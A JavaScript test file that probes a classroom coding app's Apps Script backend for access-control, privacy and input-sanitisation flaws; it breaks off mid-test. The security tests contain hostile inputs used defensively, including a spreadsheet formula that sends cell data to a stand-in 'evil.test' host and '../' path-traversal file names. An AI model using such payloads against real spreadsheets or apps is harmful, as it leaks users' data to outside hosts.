// Attacks gas/Code.gs the way a curious student with the browser console could.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { gunzipSync } from 'node:zlib';
import { createServer } from './fake-gas.mjs';

const OWNER = 'teacher@school.test';
const OTHER = 'other.teacher@school.test';
const ARI = 'ari@school.test';
const BEA = 'bea@school.test';
const ZED = 'zed@school.test';
const STRANGER = 'stranger@school.test';

function setup() {
  const server = createServer({ owner: OWNER });
  const teacher = server.as(OWNER);
  const cls = teacher('createClass', 'Period 3');
  teacher('addStudents', cls.id, [`Ari M, ${ARI}`, `Bea T <${BEA}>`]);
  teacher('setMusicOpen', cls.id, true);
  // Add a second teacher the way a person would: a row in the Teachers tab.
  server.sheets.get('Teachers').appendRow([OTHER, 'Other', '2026-01-01']);
  const other = server.as(OTHER);
  const clsB = other('createClass', 'Other class');
  other('addStudents', clsB.id, [ZED]);
  other('setMusicOpen', clsB.id, true);
  const ari = server.as(ARI);
  const bea = server.as(BEA);
  const zed = server.as(ZED);
  const ids = Object.fromEntries(teacher('listStudents', cls.id).map((s) => [s.username, s.id]));
  ari('saveWork', 't1', { code: 'ARI SECRET CODE', assets: {} });
  const beaWork = bea('submitWork', 't1', { code: 'BEA CODE', assets: {}, reflection: 'BEA REFLECTION', auto_ok: true });
  teacher('saveGrade', beaWork.id, { scores: { works: 4 }, total: 4, max_total: 12, feedback: 'PRIVATE FEEDBACK', status: 'approved' });
  return { server, teacher, other, ari, bea, zed, cls, clsB, ids, beaWork };
}
const denied = (fn) => assert.throws(fn);

test('only the two entry points can be called from a browser', () => {
  const { server } = setup();
  assert.deepEqual(server.publicFunctions().sort(), ['api', 'dailyProgressEmail', 'doGet']);
});

test('someone on no roster gets no access and no data', () => {
  const { server, cls } = setup();
  assert.equal(server.as(STRANGER)('session').role, null);
  for (const m of ['classBoard', 'myWorks', 'listClasses', 'arcade']) denied(() => server.as(STRANGER)(m, cls.id));
});

test('a signed-out request gets nothing', () => {
  const { server, cls } = setup();
  assert.equal(server.as('')('session').role, null);
  denied(() => server.as('')('classBoard', cls.id));
});

test('the deploying teacher becomes a teacher automatically, and email case does not matter', () => {
  const { server } = setup();
  assert.equal(server.as('TEACHER@school.test')('session').role, 'teacher');
  assert.equal(server.as('ARI@SCHOOL.TEST')('session').role, 'student');
});

test('a student cannot use any teacher action', () => {
  const { ari, cls, ids, beaWork } = setup();
  denied(() => ari('listClasses'));
  denied(() => ari('listStudents', cls.id));
  denied(() => ari('classWork', cls.id));
  denied(() => ari('getWorkFull', beaWork.id));
  denied(() => ari('saveGrade', beaWork.id, { status: 'approved' }));
  denied(() => ari('giveAward', ids[ARI], 'helper', ''));
  denied(() => ari('addStudents', cls.id, ['x@school.test']));
  denied(() => ari('removeStudent', ids[BEA]));
  denied(() => ari('setStudentPath', ids[ARI], 'arcade'));
  denied(() => ari('teacherUnshare', beaWork.id));
});

test('a student only ever receives their own code and grades', () => {
  const { ari, bea } = setup();
  const mine = ari('myWorks');
  assert.equal(mine.length, 1);
  assert.equal(mine[0].code, 'ARI SECRET CODE');
  assert.equal(mine[0].grade, null);
  assert.equal(bea('myWorks')[0].grade.feedback, 'PRIVATE FEEDBACK');
});

test('the class board shows progress but no code, grades, reflections, or emails', () => {
  const { ari, cls } = setup();
  const text = JSON.stringify(ari('classBoard', cls.id));
  for (const secret of ['BEA CODE', 'ARI SECRET', 'PRIVATE FEEDBACK', 'BEA REFLECTION', '@school.test']) assert.ok(!text.includes(secret), secret);
  assert.ok(text.includes('Bea T'));
});

test('a student cannot see another class', () => {
  const { zed, cls } = setup();
  denied(() => zed('classBoard', cls.id));
  denied(() => zed('arcade', cls.id));
  denied(() => zed('listSprites', cls.id));
});

test('a teacher cannot see or change another teacher\'s class', () => {
  const { other, cls, ids, beaWork } = setup();
  denied(() => other('getClass', cls.id));
  denied(() => other('listStudents', cls.id));
  denied(() => other('classBoard', cls.id));
  denied(() => other('classWork', cls.id));
  denied(() => other('getWorkFull', beaWork.id));
  denied(() => other('saveGrade', beaWork.id, { status: 'approved' }));
  denied(() => other('removeStudent', ids[ARI]));
  denied(() => other('deleteClass', cls.id));
  denied(() => other('addStudents', cls.id, ['x@school.test']));
  denied(() => other('giveAward', ids[ARI], 'helper', ''));
  assert.equal(other('listClasses').length, 1);
});

test('a student cannot approve their own work or forge fields', () => {
  const { ari, teacher, cls } = setup();
  const w = ari('saveWork', 't2', { code: 'x', assets: {}, status: 'approved', shared: true, student_id: 'someone-else', stretch_done: 99 });
  assert.equal(w.status, 'in_progress');
  assert.equal(w.shared, false);
  assert.equal(w.stretch_done, 3);
  const all = teacher('classWork', cls.id).filter((x) => x.lesson_id === 't2');
  assert.equal(all.length, 1);
  assert.notEqual(all[0].student_id, 'someone-else');
});

test('approved work is locked, and returned work can be fixed and resubmitted', () => {
  const { bea, teacher, beaWork } = setup();
  denied(() => bea('saveWork', 't1', { code: 'changed' }));
  denied(() => bea('submitWork', 't1', { code: 'changed' }));
  teacher('saveGrade', beaWork.id, { scores: {}, total: 1, max_total: 12, feedback: 'Fix it', status: 'returned' });
  assert.equal(bea('saveWork', 't1', { code: 'fixed', assets: {} }).status, 'returned');
  assert.equal(bea('submitWork', 't1', { code: 'fixed', assets: {} }).status, 'submitted');
});

test('a student can change their look but not their name, and picks a road only once', () => {
  const { ari, teacher, cls, ids } = setup();
  const s = ari('updateProfile', { avatar: { hat: 'cap' }, display_name: 'Hacker', class_id: 'x', email: 'bea@school.test', path: 'arcade', game_name: 'Mine' });
  assert.equal(s.display_name, 'Ari M');
  assert.equal(s.class_id, cls.id);
  assert.equal(s.avatar.hat, 'cap');
  assert.equal(ari('session').student.username, ARI);
  denied(() => ari('updateProfile', { path: 'platformer' }));
  denied(() => ari('updateProfile', { avatar: { junk: 'x'.repeat(3000) } }));
  teacher('setStudentPath', ids[ARI], 'platformer');
  assert.equal(ari('session').student.path, 'platformer');
});

test('nobody can inject a formula into the Sheet', () => {
  const { ari, teacher, cls } = setup();
  const formula = '=IMPORTXML("https://evil.test/?"&A1,"//a")';
  const w = ari('saveWork', 't3', { code: formula, assets: {}, reflection: formula });
  ari('updateProfile', { game_name: formula });
  teacher('addStudents', cls.id, [`=HYPERLINK("x"), new@school.test`]);
  teacher('createClass', formula);
  assert.equal(ari('myWorks').find((x) => x.id === w.id).reflection, formula);
  assert.equal(ari('session').student.game_name, formula);
});

test('long programs survive the 50,000 character cell limit, intact', () => {
  const { ari } = setup();
  const code = `// ${'x'.repeat(120000)}\n=weird`;
  ari('saveWork', 't4', { code, assets: { hero: 'data:image/png;base64,AAAA' } });
  const w = ari('myWorks').find((x) => x.lesson_id === 't4');
  assert.equal(w.code, code);
  assert.equal(w.assets.hero, 'data:image/png;base64,AAAA');
  denied(() => ari('saveWork', 't5', { code: 'x'.repeat(600000) }));
});

test('projects can hold extra code files, with safe names only', () => {
  const { ari, bea, cls, teacher } = setup();
  const files = { 'helpers.js': 'function hi() {}', 'sketch.js': 'x', '../evil.js': 'x', 'a b.js': 'x', 'notes.txt': 'x' };
  const saved = ari('saveWork', 't2', { code: 'hi();', assets: {}, files });
  assert.deepEqual(saved.files, { 'helpers.js': 'function hi() {}' });
  assert.equal(ari('myWorks').find((w) => w.lesson_id === 't2').files['helpers.js'], 'function hi() {}');
  const w = teacher('classWork', cls.id).find((x) => x.lesson_id === 't2');
  assert.equal(teacher('getWorkFull', w.id).files['helpers.js'], 'function hi() {}');
  ari('setShared', 't2', true);
  assert.equal(bea('arcade', cls.id).find((g) => g.lesson_id === 't2').files['helpers.js'], 'function hi() {}');
  const many = Object.fromEntries(Array.from({ length: 12 }, (_, i) => [`f${i}.js`, 'x']));
  assert.equal(Object.keys(ari('saveWork', 't3', { code: '', assets: {}, files: many }).files).length, 8);
});

test('special characters and quotes come back exactly', () => {
  const { ari } = setup();
  const code = 'text("héllo \\"é\\" 🎮", 1, 2);\n\t~tilde\n+plus\n@at';
  ari('saveWork', 't6', { code, assets: {}, reflection: '~leading tilde' });
  const w = ari('myWorks').find((x) => x.lesson_id === 't6');
  assert.equal(w.code, code);
  assert.equal(w.reflection, '~leading tilde');
});

test('reading the board does not load stored code', () => {
  const { server, ari, cls } = setup();
  ari('saveWork', 't2', { code: 'y'.repeat(100000), assets: {} });
  const works = server.sheets.get('Works');
  const orig = works.getRange.bind(works);
  let widest = 0;
  works.getRange = (r, c, nr, nc) => { widest = Math.max(widest, nc || 1); return orig(r, c, nr, nc); };
  ari('classBoard', cls.id);
  assert.ok(widest <= 14, `read ${widest} columns`);
});

test('a daily plan is the teacher\'s alone, and bad input is cleaned', () => {
  const { teacher, other, ari, cls } = setup();
  denied(() => ari('getClassPlan', cls.id));
  denied(() => ari('saveClassPlan', cls.id, { question: 'x' }));
  denied(() => other('getClassPlan', cls.id));
  denied(() => other('saveClassPlan', cls.id, { question: 'x' }));
  const saved = teacher('saveClassPlan', cls.id, { day: '2026-11-08', question: `=BAD()${'x'.repeat(400)}`, focus: 'Keep going', standards: ['6-8.CT.b.5', 'junk', '<b>'], timer_end: 'not a date' });
  assert.equal(saved.question.length, 200);
  assert.deepEqual(saved.standards, ['6-8.CT.b.5']);
  assert.equal(saved.timer_end, '');
  teacher('saveClassPlan', cls.id, { day: '2026-11-08', question: 'Second', timer_end: '2026-11-08T15:00:00Z' });
  const plan = teacher('getClassPlan', cls.id);
  assert.equal(plan.question, 'Second');
  assert.equal(plan.lesson, '');
  assert.equal(teacher('saveClassPlan', cls.id, { day: '2026-11-08', lesson: 'c3' }).lesson, 'c3');
  assert.equal(teacher('saveClassPlan', cls.id, { day: '2026-11-08', lesson: '=EVIL()' }).lesson, '');
  // Focus mode: only whole lesson numbers are kept, in order, once each.
  assert.deepEqual(teacher('saveClassPlan', cls.id, { day: '2026-11-08', lessons: [5, 3, '4', 3, 'x', 999, -1, 2.5] }).lessons, [3, 4, 5]);
  assert.deepEqual(teacher('saveClassPlan', cls.id, { day: '2026-11-08', lessons: '=EVIL()' }).lessons, []);
  assert.equal(plan.timer_end, '2026-11-08T15:00:00.000Z');
});

test('work waiting in every class comes as one light list, only for the teacher who owns it', () => {
  const { teacher, other, ari, cls } = setup();
  denied(() => ari('waitingWork'));
  const mine = teacher('waitingWork');
  const all = teacher('classWork', cls.id).filter((w) => w.status === 'submitted');
  assert.deepEqual(mine.map((w) => w.id).sort(), all.map((w) => w.id).sort());
  for (const w of mine) { assert.equal(w.class_id, cls.id); assert.deepEqual(Object.keys(w).sort(), ['class_id', 'id', 'submitted_at']); }
  assert.deepEqual(other('waitingWork'), []);
});

test('the growth quiz: owed at sign-in, handed in once, and only the class\'s own teacher sees it', () => {
  const { teacher, other, ari, bea, zed, cls } = setup();
  // Every student owes the pre quiz until they hand it in.
  assert.equal(ari('session').diag, 'pre');
  denied(() => ari('diagnosticResults', cls.id));
  denied(() => ari('setDiagnostic', cls.id, 'off'));
  const sent = ari('submitDiagnostic', 'pre', { q1: 2, q2: -1, q3: 99, evil: 1, q4: '=BAD()' });
  assert.equal(sent.saved, true);
  assert.equal(sent.pre, null);
  assert.equal(ari('session').diag, '');
  assert.equal(bea('session').diag, 'pre');
  // A second press changes nothing, and junk never reaches the Sheet.
  ari('submitDiagnostic', 'pre', { q1: 0 });
  let got = teacher('diagnosticResults', cls.id);
  assert.equal(got.rows.length, 1);
  assert.deepEqual(got.rows[0].answers, { q1: 2, q2: -1 });
  assert.throws(() => ari('submitDiagnostic', 'final', {}));
  // The teacher opens the post quiz: now that is what is owed, and the student gets their first answers back to compare.
  denied(() => other('setDiagnostic', cls.id, 'post'));
  denied(() => other('diagnosticResults', cls.id));
  assert.equal(teacher('setDiagnostic', cls.id, 'post').diag, 'post');
  assert.equal(ari('session').diag, 'post');
  assert.deepEqual(ari('submitDiagnostic', 'post', { q1: 2, q2: 1 }).pre, { q1: 2, q2: -1 });
  assert.equal(ari('session').diag, '');
  got = teacher('diagnosticResults');
  assert.deepEqual(got.rows.map((r) => r.kind).sort(), ['post', 'pre']);
  assert.ok(got.classes.every((c) => c.id === cls.id || c.id !== undefined));
  assert.ok(!JSON.stringify(got).includes('@'), 'no emails in the results');
  // Another teacher's results hold none of this class, and their own student is asked too.
  assert.equal(other('diagnosticResults').rows.length, 0);
  assert.equal(zed('session').diag, 'pre');
  // Off means nobody is asked. Anything else typed in is the pre quiz.
  teacher('setDiagnostic', cls.id, 'off');
  assert.equal(bea('session').diag, '');
  assert.equal(teacher('setDiagnostic', cls.id, '=EVIL()').diag, '');
  assert.equal(bea('session').diag, 'pre');
});

test('the class board gives dates for achievements, and still no private details', () => {
  const { ari, cls } = setup();
  const b = ari('classBoard', cls.id).find((s) => s.display_name === 'Bea T');
  assert.ok(b.works[0].submitted_at);
  assert.ok(!JSON.stringify(b).includes('PRIVATE FEEDBACK'));
});

const person = (id, name, email) => ({ userId: id, profile: { name: { fullName: name }, emailAddress: email } });
const classroomData = () => ({
  courses: [{ id: 'c1', name: 'Game Design', section: 'P3' }, { id: 'c2', name: 'Robotics' }, { id: 'c3', name: 'Art' }],
  rosters: {
    c1: [person('g1', 'Ava Marie Lopez', 'ava@school.test'), person('g2', 'Ben Tran', 'ben@school.test'), person('g3', 'Cy', 'cy@school.test'), person('g4', 'No Email', '')],
    c2: [person('g2', 'Ben Tran', 'ben@school.test'), person('g5', 'Dee Fox', 'dee@school.test')],
  },
  work: { c1: [{ id: 'w1', title: 'Essay', alternateLink: 'https://cr/w1', dueDate: { year: 2020, month: 1, day: 1 } }, { id: 'w2', title: 'Quiz', alternateLink: 'https://cr/w2', dueDate: { year: 2099, month: 1, day: 1 } }, { id: 'w3', title: 'Poster', alternateLink: 'https://cr/w3' }] },
  subs: { c1: [
    { userId: 'g1', courseWorkId: 'w1', state: 'CREATED' }, { userId: 'g1', courseWorkId: 'w2', state: 'CREATED' }, { userId: 'g1', courseWorkId: 'w3', state: 'TURNED_IN', late: true },
    { userId: 'g2', courseWorkId: 'w1', state: 'RETURNED', assignedGrade: 9 }, { userId: 'g2', courseWorkId: 'w3', state: 'TURNED_IN' },
    { userId: 'stranger', courseWorkId: 'w1', state: 'CREATED' },
  ] },
});

function classroomSetup() {
  const server = createServer({ owner: OWNER, classroom: classroomData() });
  const t = server.as(OWNER);
  t('listClasses');
  server.sheets.get('Teachers').appendRow([OTHER, 'Other', '2026-01-01']);
  const [r] = t('importCourses', ['c1']);
  return { server, t, r, cid: r.class_id };
}

test('importing brings in a course across pages, with last initials only', () => {
  const { t, r, cid } = classroomSetup();
  assert.equal(r.added, 3);
  assert.equal(r.skipped.length, 1);
  const names = t('listStudents', cid).map((s) => s.display_name).sort();
  assert.deepEqual(names, ['Ava L', 'Ben T', 'Cy']);
  assert.ok(!JSON.stringify(t('classBoard', cid)).includes('Lopez'));
  assert.equal(t('listGoogleCourses').find((c) => c.id === 'c1').linked, true);
  assert.equal(t('listGoogleCourses').length, 3);
});

test('importing again adds only new students, and reports who left without removing them', () => {
  const data = classroomData();
  const server = createServer({ owner: OWNER, classroom: data });
  const t = server.as(OWNER);
  const [first] = t('importCourses', ['c1']);
  data.rosters.c1 = data.rosters.c1.filter((p) => p.userId !== 'g3').concat(person('g9', 'New Kid', 'new@school.test'));
  const [again] = t('importCourses', ['c1']);
  assert.equal(again.class_id, first.class_id);
  assert.equal(again.added, 1);
  assert.equal(again.matched, 2);
  assert.equal(again.gone, 1);
  assert.equal(t('listStudents', first.class_id).length, 4);
  assert.equal(t('listClasses').length, 1);
});

test('a student in two courses is reported, not duplicated', () => {
  const { t } = classroomSetup();
  const [r] = t('importCourses', ['c2']);
  assert.equal(r.added, 1);
  assert.ok(r.skipped.some((x) => x.includes('already in ')));
});

test('only the deploying teacher can reach Google Classroom', () => {
  const { server, cid } = classroomSetup();
  const other = server.as(OTHER);
  const student = server.as('ava@school.test');
  denied(() => other('listGoogleCourses'));
  denied(() => other('importCourses', ['c1']));
  denied(() => other('classroomWork', cid));
  denied(() => other('setDigest', true));
  denied(() => other('classAlerts', cid));
  denied(() => student('listGoogleCourses'));
  denied(() => student('importCourses', ['c1']));
  denied(() => student('classroomWork', cid));
  denied(() => student('classAlerts', cid));
  denied(() => student('getPace', cid));
  denied(() => student('savePace', cid, {}));
  denied(() => server.as(OWNER)('importCourses', ['not-mine']));
});

test('assignments show each student\'s status, across pages', () => {
  const { t, cid } = classroomSetup();
  const data = t('classroomWork', cid);
  assert.equal(data.assignments.length, 3);
  const ava = data.students.find((s) => s.display_name === 'Ava L');
  assert.equal(ava.cells.w1.state, 'missing');
  assert.equal(ava.cells.w2.state, 'assigned');
  assert.equal(ava.cells.w3.state, 'late');
  assert.equal(ava.missing, 1);
  const ben = data.students.find((s) => s.display_name === 'Ben T');
  assert.equal(ben.cells.w1.state, 'graded');
  assert.equal(ben.cells.w1.grade, 9);
  assert.equal(ben.cells.w3.state, 'done');
});

test('alerts include Classroom work, and an email goes only to the deploying teacher', () => {
  const { server, t, cid } = classroomSetup();
  const yearAgo = new Date(Date.now() - 86400000 * 100).toISOString().slice(0, 10);
  const soon = new Date(Date.now() + 86400000 * 5).toISOString().slice(0, 10);
  t('savePace', cid, { term_start: yearAgo, term_end: soon });
  const a = t('classAlerts', cid, true).students.find((s) => s.display_name === 'Ava L');
  assert.equal(a.level, 'behind');
  assert.ok(a.reasons.some((r) => r.includes('missing in Classroom')));
  denied(() => server.run('ava@school.test', 'dailyProgressEmail'));
  assert.equal(server.mail.length, 0);
  const day = new Date().getDay();
  server.run(OWNER, 'dailyProgressEmail');
  server.run(OWNER, 'dailyProgressEmail');
  if (day !== 0 && day !== 6) {
    assert.equal(server.mail.length, 1, 'one email per day');
    assert.equal(server.mail[0].to, OWNER);
    assert.ok(server.mail[0].body.includes('Ava L'));
    assert.ok(!server.mail[0].body.includes('Lopez'));
  }
  t('setDigest', true);
  t('setDigest', true);
  assert.equal(server.triggers.length, 1);
  assert.equal(t('getDigest').on, true);
  t('setDigest', false);
  assert.equal(t('getDigest').on, false);
});

test('pace dates are checked', () => {
  const { t, cid } = classroomSetup();
  t('savePace', cid, { term_start: '<b>', term_end: '2026-12-20' });
  assert.deepEqual(t('getPace', cid), { term_start: '', term_end: '2026-12-20' });
});

test('sharing is visible inside the class only, and a teacher can take it down', () => {
  const { ari, bea, zed, teacher, cls } = setup();
  ari('setShared', 't1', true);
  const games = bea('arcade', cls.id);
  assert.equal(games.length, 1);
  assert.equal(games[0].code, 'ARI SECRET CODE');
  assert.equal(games[0].student.display_name, 'Ari M');
  assert.ok(!JSON.stringify(games).includes('@school.test'));
  denied(() => zed('arcade', cls.id));
  teacher('teacherUnshare', games[0].id);
  assert.equal(bea('arcade', cls.id).length, 0);
});

function teamSetup() {
  const s = setup();
  const named = (n) => s.teacher('listStudents', s.cls.id).find((x) => x.display_name.startsWith(n)).id;
  return { ...s, ariId: named('Ari'), beaId: named('Bea') };
}

test('groups: 2 or 3 from one class, set only by the teacher', () => {
  const { teacher, other, ari, cls, ariId, beaId } = teamSetup();
  denied(() => teacher('saveTeams', cls.id, 'c6', [[ariId]]));
  denied(() => teacher('saveTeams', cls.id, 'c6', [[ariId, ariId]]));
  denied(() => teacher('saveTeams', cls.id, 'c6', [[ariId, 'someone-else']]));
  denied(() => ari('saveTeams', cls.id, 'c6', [[ariId, beaId]]));
  denied(() => other('saveTeams', cls.id, 'c6', [[ariId, beaId]]));
  denied(() => ari('listTeams', cls.id));
  denied(() => other('listTeams', cls.id));
  denied(() => teacher('saveTeams', cls.id, 'p1', [[ariId, beaId]]));
  teacher('saveTeams', cls.id, 'c6', [[ariId, beaId]]);
  assert.equal(teacher('listTeams', cls.id).length, 1);
});

test('groups: one person per file, shared code, and each line credited to who typed it', () => {
  const { teacher, ari, bea, zed, cls, ariId, beaId } = teamSetup();
  teacher('saveTeams', cls.id, 'c6', [[ariId, beaId]]);
  assert.equal(zed('teamFor', 'c6', null, {}), null);
  denied(() => zed('takeKeyboard', 'c6', null));

  ari('takeKeyboard', 'c6', { code: 'starter();', assets: {}, files: {} });
  denied(() => bea('takeKeyboard', 'c6', null));

  ari('saveWork', 'c6', { code: 'starter();\nariLine();\nariTwo();', assets: {}, files: {} });
  assert.match(bea('teamFor', 'c6', null, {}).doc.code, /ariTwo/);

  // Someone not at the keyboard can't change the code, and can't get credit for it.
  const blocked = bea('saveWork', 'c6', { code: 'beaTakesOver();', assets: {}, files: {}, reflection: 'mine' });
  assert.equal(blocked.team_lost, true);
  assert.match(blocked.code, /ariLine/);
  assert.equal(blocked.reflection, 'mine');

  ari('passKeyboard', 'c6');
  bea('takeKeyboard', 'c6', null);
  bea('saveWork', 'c6', { code: 'starter();\nariLine();\nbeaLine();', assets: {}, files: {} });

  const [team] = teacher('listTeams', cls.id);
  const stats = (id) => team.members.find((m) => m.id === id);
  assert.equal(team.starter_lines, 1, 'starter code is nobody\'s contribution');
  assert.equal(stats(ariId).lines, 1);
  assert.equal(stats(beaId).lines, 1);
  assert.equal(stats(ariId).added, 2);
  assert.equal(stats(beaId).removed, 1);

  // Contribution records are for the teacher, and each student reports for themselves.
  denied(() => bea('submitWork', 'c6', { reflection: 'done' }));
  bea('submitWork', 'c6', { reflection: 'done', contribution: 'I fixed the ending.' });
  assert.equal(JSON.stringify(ari('teamFor', 'c6', null, {})).includes('fixed the ending'), false);
  assert.equal(teacher('listTeams', cls.id)[0].members.find((m) => m.id === beaId).note, 'I fixed the ending.');
});

test('groups: members edit different files at the same time without overwriting each other', () => {
  const { teacher, ari, bea, cls, ariId, beaId } = teamSetup();
  teacher('saveTeams', cls.id, 'c6', [[ariId, beaId]]);
  ari('takeKeyboard', 'c6', { code: 'setup();', assets: {}, files: {} }, 'sketch.js');
  denied(() => bea('takeKeyboard', 'c6', null, 'sketch.js'));
  denied(() => bea('takeKeyboard', 'c6', null, '../evil'));

  // Bea makes her own file while Ari types in sketch.js. Making it gives her its keyboard.
  const b1 = bea('saveWork', 'c6', { code: 'setup();', assets: {}, files: { 'enemies.js': 'function enemy() {}' } });
  assert.equal(b1.team_lost, false);
  assert.equal(bea('teamFor', 'c6', null, {}).holders['enemies.js'], beaId);

  // Both save at once, each with a stale copy of the other's file. Neither overwrites the other.
  const a2 = ari('saveWork', 'c6', { code: 'setup();\nari();', assets: {}, files: {} });
  assert.equal(a2.team_lost, true, 'Ari\'s browser had no enemies.js yet, so it is told to catch up');
  bea('saveWork', 'c6', { code: 'setup();', assets: {}, files: { 'enemies.js': 'function enemy() {}\nfunction boss() {}' } });
  const doc = ari('teamFor', 'c6', null, {}).doc;
  assert.equal(doc.code, 'setup();\nari();', 'Bea\'s stale sketch.js did not undo Ari\'s line');
  assert.match(doc.files['enemies.js'], /boss/, 'Ari\'s missing enemies.js did not delete Bea\'s file');

  // Ari can't edit Bea's file, even by sending it.
  ari('saveWork', 'c6', { code: 'setup();\nari();', assets: {}, files: { 'enemies.js': 'hacked' } });
  assert.match(ari('teamFor', 'c6', null, {}).doc.files['enemies.js'], /boss/);

  // Letting go of a file frees it for a teammate.
  bea('passKeyboard', 'c6', 'enemies.js');
  ari('takeKeyboard', 'c6', null, 'enemies.js');
  ari('saveWork', 'c6', { code: 'setup();\nari();', assets: {}, files: { 'enemies.js': 'function enemy() {}\nfunction boss() {}\nfunction ariBoss() {}' } });
  const team = teacher('listTeams', cls.id)[0];
  assert.ok(team.members.find((m) => m.id === beaId).lines >= 2, 'Bea is credited for her lines');
  assert.ok(team.members.find((m) => m.id === ariId).lines >= 2, 'Ari is credited for hers');
  // Each member's own record holds the merged project, for grading.
  assert.match(teacher('getWorkFull', teacher('classWork', cls.id).find((w) => w.lesson_id === 'c6' && w.student_id === beaId).id).files['enemies.js'], /ariBoss/);
});

test('a group grade can go to teammates who submitted, and only them', () => {
  const { teacher, ari, bea, cls, ariId, beaId } = teamSetup();
  teacher('saveTeams', cls.id, 'c6', [[ariId, beaId]]);
  ari('takeKeyboard', 'c6', { code: 'x();', assets: {}, files: {} });
  const a = ari('submitWork', 'c6', { code: 'x();\ny();', assets: {}, files: {}, contribution: 'I typed.' });
  teacher('saveGrade', a.id, { scores: {}, total: 10, max_total: 12, feedback: '', status: 'approved', to_team: true });
  const works = teacher('classWork', cls.id).filter((w) => w.lesson_id === 'c6');
  assert.equal(works.find((w) => w.student_id === ariId).status, 'approved');
  assert.notEqual(works.find((w) => w.student_id === beaId)?.status, 'approved');
  bea('submitWork', 'c6', { contribution: 'I tested.' });
  const b = teacher('classWork', cls.id).find((w) => w.lesson_id === 'c6' && w.student_id === beaId);
  teacher('saveGrade', b.id, { scores: {}, total: 9, max_total: 12, feedback: '', status: 'approved' });
  assert.equal(teacher('classWork', cls.id).find((w) => w.id === b.id).grade.total, 9, 'students can get different grades');
});

test('named assignments are made ahead, and grades go to them scaled to their points', () => {
  const data = classroomData();
  const server = createServer({ owner: OWNER, classroom: data });
  const t = server.as(OWNER);
  t('listClasses');
  server.sheets.get('Teachers').appendRow([OTHER, 'Other', '2026-01-01']);
  const [r] = t('importCourses', ['c1']);
  const s = server.as('ava@school.test');
  const L1 = { key: 'L1', ids: ['t1'] };
  const L6 = { key: 'L6', ids: ['p1', 'a1', 's1', 'm1'] };
  const item = { ...L1, title: 'Hello, Canvas', points: 100, due: '2030-01-15', description: 'Draw a scene.' };

  // Only the deploying teacher, on their own class, with sensible input.
  denied(() => s('createAssignments', r.class_id, [item], { publish: true }));
  denied(() => server.as(OTHER)('createAssignments', r.class_id, [item], { publish: true }));
  denied(() => t('createAssignments', r.class_id, [{ ...item, key: 'x1' }], {}));
  denied(() => s('pushGrades', r.class_id, [L1]));
  assert.equal(t('createAssignments', r.class_id, [{ ...item, title: ' ' }], {}).failed.length, 1);
  assert.equal(t('createAssignments', r.class_id, [{ ...item, due: 'soon' }], {}).failed.length, 1);

  // Made before anyone has been graded, with the teacher's name, points, and due date.
  const made = t('createAssignments', r.class_id, [item, { ...L6, title: 'Unit 2: First Fork', points: 12, due: '' }], { publish: true });
  assert.equal(made.created, 2);
  // Due dates reach the class display and the class's own students, and nobody else. Dates only.
  assert.deepEqual(t('classDue', r.class_id), { L1: '2030-01-15' });
  assert.deepEqual(s('classDue', r.class_id), { L1: '2030-01-15' });
  denied(() => s('classDue', 'another-class'));
  denied(() => server.as(OTHER)('classDue', r.class_id));
  assert.equal(data.created[0].title, 'Hello, Canvas');
  assert.equal(data.created[0].state, 'PUBLISHED');
  assert.equal(data.created[0].maxPoints, 100);
  assert.ok(data.created[0].dueDate && data.created[0].dueTime);
  assert.equal(data.created[1].dueDate, undefined, 'due date is optional');
  // The link opens that stop, and without the topics permission the assignment is still made, with no topic.
  assert.equal(data.created[0].materials[0].link.url, 'https://script.test/exec?stop=L1');
  assert.equal(data.created[1].materials[0].link.url, 'https://script.test/exec?stop=L6');
  assert.equal(made.topic, false);
  assert.equal(data.created[0].topicId, undefined);
  assert.equal(data.created[0].description, 'Draw a scene.');
  assert.equal(t('createAssignments', r.class_id, [item], {}).skipped.length, 1, 'no second copy');
  const drafts = t('createAssignments', r.class_id, [{ key: 'L2', ids: ['t3'], title: 'It Moves!', points: 10 }], {});
  assert.equal(drafts.created, 1);
  assert.equal(data.created[2].state, 'DRAFT');

  let status = t('gradeSyncStatus', r.class_id, [L1, L6]);
  assert.equal(status.items[0].synced, true);
  assert.equal(status.items[0].title, 'Hello, Canvas');
  assert.equal(status.items[0].waiting, 0);

  // Grade in the app, then one button sends everything that changed.
  data.madeSubs = { c1: [{ id: 'sub1', userId: 'g1', courseWorkId: 'made-1' }, { id: 'sub2', userId: 'g1', courseWorkId: 'made-2' }] };
  const w = s('submitWork', 't1', { code: 'a', assets: {} });
  t('saveGrade', w.id, { scores: {}, total: 9, max_total: 12, feedback: 'SECRET', status: 'approved' });
  t('setStudentPath', t('listStudents', r.class_id)[0].id, 'adventure');
  const w2 = s('submitWork', 'a1', { code: 'b', assets: {} });
  t('saveGrade', w2.id, { scores: {}, total: 12, max_total: 12, feedback: '', status: 'approved' });
  assert.equal(t('gradeSyncStatus', r.class_id, [L1, L6]).items[0].waiting, 1);
  // A return that fails leaves the grade sent, says so, and is tried again at the next send.
  data.failReturn = true;
  const out = t('pushGrades', r.class_id, [L1, L6]);
  assert.equal(out.sent, 2);
  assert.equal(out.returned, 0);
  assert.equal(out.failed.length, 2);
  assert.match(out.failed[0], /set but the work was not returned/);
  data.failReturn = false;
  const again = t('pushGrades', r.class_id, [L1, L6]);
  assert.deepEqual([again.sent, again.returned], [0, 2], 'the grade is not sent twice; the work is returned');
  assert.deepEqual(data.returnedSubs[0], { courseId: 'c1', workId: 'made-1', subId: 'sub1' });
  assert.equal(data.patched.length, 2);
  assert.deepEqual(data.patched[0], { courseId: 'c1', workId: 'made-1', subId: 'sub1', draftGrade: 75, assignedGrade: 75 });
  assert.equal(data.patched[1].draftGrade, 12, 'a road lesson counts toward its lesson number');
  assert.equal(JSON.stringify(data.created).includes('SECRET'), false, 'feedback stays private');
  status = t('gradeSyncStatus', r.class_id, [L1, L6]);
  assert.equal(status.items[0].waiting + status.items[1].waiting, 0);
  const quiet = t('pushGrades', r.class_id, [L1, L6]);
  assert.deepEqual([quiet.sent, quiet.returned], [0, 0], 'nothing changed, nothing sent or returned');
  assert.equal(data.returnedSubs.length, 2);

  // A changed grade goes again, to the same assignment.
  t('saveGrade', w.id, { scores: {}, total: 12, max_total: 12, feedback: '', status: 'approved' });
  t('pushGrades', r.class_id, [L1, L6]);
  assert.equal(data.created.length, 3);
  assert.equal(data.patched[2].assignedGrade, 100);
  assert.equal(data.returnedSubs.length, 3, 'a changed grade is returned again');

  // Kept the same as Classroom really is. A grade changed there is put right, work a student
  // turned in again is returned again, and when nothing differs nothing is touched.
  data.madeSubs.c1[0].assignedGrade = 3;
